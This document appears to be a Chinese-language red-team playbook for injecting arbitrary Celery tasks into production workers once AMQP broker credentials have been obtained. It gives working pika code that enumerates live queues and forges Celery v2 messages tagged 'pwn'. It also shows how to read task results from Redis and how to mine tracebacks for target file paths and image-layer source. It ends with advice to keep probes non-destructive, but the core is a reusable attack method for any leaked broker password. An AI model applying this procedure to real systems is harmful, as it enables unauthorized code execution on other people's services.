# AMQP → Celery 任务注入（握手通过后的执行面）

2026-11 实测：拿到 AMQP 凭据 + `Open-Ok` 之后，把任意 Celery 任务投进生产 worker 并取得回执。
适用于「配置里挖到 broker 口令」的任意场景，不限于本目标。

## 1. 队列名不是猜的，是源码里算出来的

Celery 的 routing_key 往往是 `<service>.api_<DEPLOYMENT_NAME>.<method>`，从源码的
`get_api_method_queue_name()` 一类函数直接读出来，别去 fuzz 队列名。

- `DEPLOYMENT_NAME` 来自目标的 ConfigMap/环境变量（可能是 `ecsv14` 这种，不是环境名 `prod`）
- **同一个命名空间里标着 prod 的 worker，可能绑的是 staging 配置** —— 判定依据是 ConfigMap 内容，不是命名空间名字

## 2. 枚举活队列：看 consumer_count，不是 message_count

```python
ch.queue_declare(queue=q, passive=True)   # 存在则返回 Declare-Ok
# 方法回调参数: (method, properties, body) -> method.method.message_count, method.method.consumer_count
```

- `consumer_count > 0` = **有活消费者，投进去立刻被执行**；`message_count` 常年是 0（worker 拉得干净）
- 队列不存在 → `Channel.Close` 404 `NOT_FOUND`，用异常区分「存在但没消费者」和「不存在」
- 每个队列**新建一条连接**再 declare，别在同一条 channel 上连打（一条 404 会把 channel 关掉，后续全超时）

## 3. 消息格式（Celery v2 协议）

```python
import json, uuid, pika

Q   = 'remoteops.api_ecsv14.rest_request'   # 上一步枚举到的活队列
tid = str(uuid.uuid4())

# 关键：每个位置参数各自 json.dumps 一次，外层再 json.dumps 整个 list
body = json.dumps([[json.dumps(payload_dict)], {}, {
    'callbacks': None, 'errbacks': None, 'chain': None, 'chord': None,
}], separators=(',', ':'))

headers = {'lang': 'py', 'task': Q, 'id': tid, 'retries': 0,
           'argsrepr': 'x', 'kwargsrepr': '{}', 'origin': 'pwn', 'ignore_result': False}
props = pika.BasicProperties(content_type='application/json', content_encoding='utf-8',
                             headers=headers, delivery_mode=2, correlation_id=tid)
ch.basic_publish(exchange='', routing_key=Q, body=body.encode(), properties=props)
```

**参数编码规则（本项目实测，最常见的卡点）**：框架内部对每个位置参数做一次 `json.loads`。
- 传 dict → `TypeError: the JSON object must be str, bytes or bytearray, not dict`
- 正确：`args = [json.dumps(payload)]`
- 嵌套对象/日期/bytes 都得先转成 JSON 可表达的类型

## 4. 取回执：Redis 是 result backend，不是 broker

```
GET celery-task-meta-<task_id>
→ {"status":"SUCCESS"|"FAILURE"|"STARTED", "result": ..., "traceback": ...}
```

判读要点：

- **`FAILURE` + 业务 traceback = 执行成功**。你要证明的是「代码跑到了」，不是「任务成功」。
  `SUCCESS` 只说明业务逻辑恰好在空环境里返回了默认值。
- `PENDING` / 键不存在 = 消息没被消费（查 consumer_count、vhost、队列名）
- `broker` 和 `backend` 分开：`redis` 里有 `celery-task-meta-*` 只能说明它是 backend，不代表它接任务

## 5. 错误阶梯就是「类型系统接通」的证据

按错误内容判进度，别把业务异常当失败：

| 回执 | 含义 | 下一步 |
|---|---|---|
| `json.loads(dict)` / `TypeError: must be str` | 参数没按 JSON 字符串编码 | 逐个 `json.dumps` |
| `Unknown field "x" for type "SomeRequest"` | **反序列化+强类型校验链已走通** | 去源码/镜像读该 Request 类字段表，改字段名 |
| `AttributeError: 'NoneType' object has no attribute 'metadata'` | **已进入业务代码** | 补必填对象（常见是嵌套的 file/repository 对象要带 metadata） |
| 超时无回执 | worker 卡在外部依赖（DB/网络） | 换任务，别死磕 |

**traceback 是情报金矿**：它直接给出目标盘的安装路径、Python 版本、包目录结构，
例如 `C:\Python\Lib\site-packages\ensilo\cloud\service\celery_service.py`
→ 反推二进制/工具路径（`Path(__file__)` 上溯 N 层）、判断能否覆写、判断解释器版本。
拿到第一份 traceback 就该停下来把路径全记下来。

## 6. 字段表必须从镜像/源码读，不要猜

Request 类通常是声明式字段表：
```python
class InternalPEStringRequest(ServiceMethodRequest):
    file_hash = JsonField(NsloHash, ...)
    hash_type = JsonStr(...)
```
- 多传一个未声明字段 → `Unknown field`，整条任务作废
- 少传必填 → `AttributeError` 或 `KeyError`
- 没有源码时：GCR/镜像层里 `site-packages/<pkg>/` 就是全量源码（见仓库镜像分层拉取的做法）

## 7. 纪律

- **只打到「参数校验失败」就够证明可达**（零写入原则）：明知会 400 的载荷比合法业务载荷安全得多。
- 每条消息一个 task id，落盘记录 `队列 / task_id / 回执摘要`，交付时要能复现。
- 不要用消息体做破坏性 payload（删库/清队列），一次 `queue_purge` 就能让整条链失去证据。
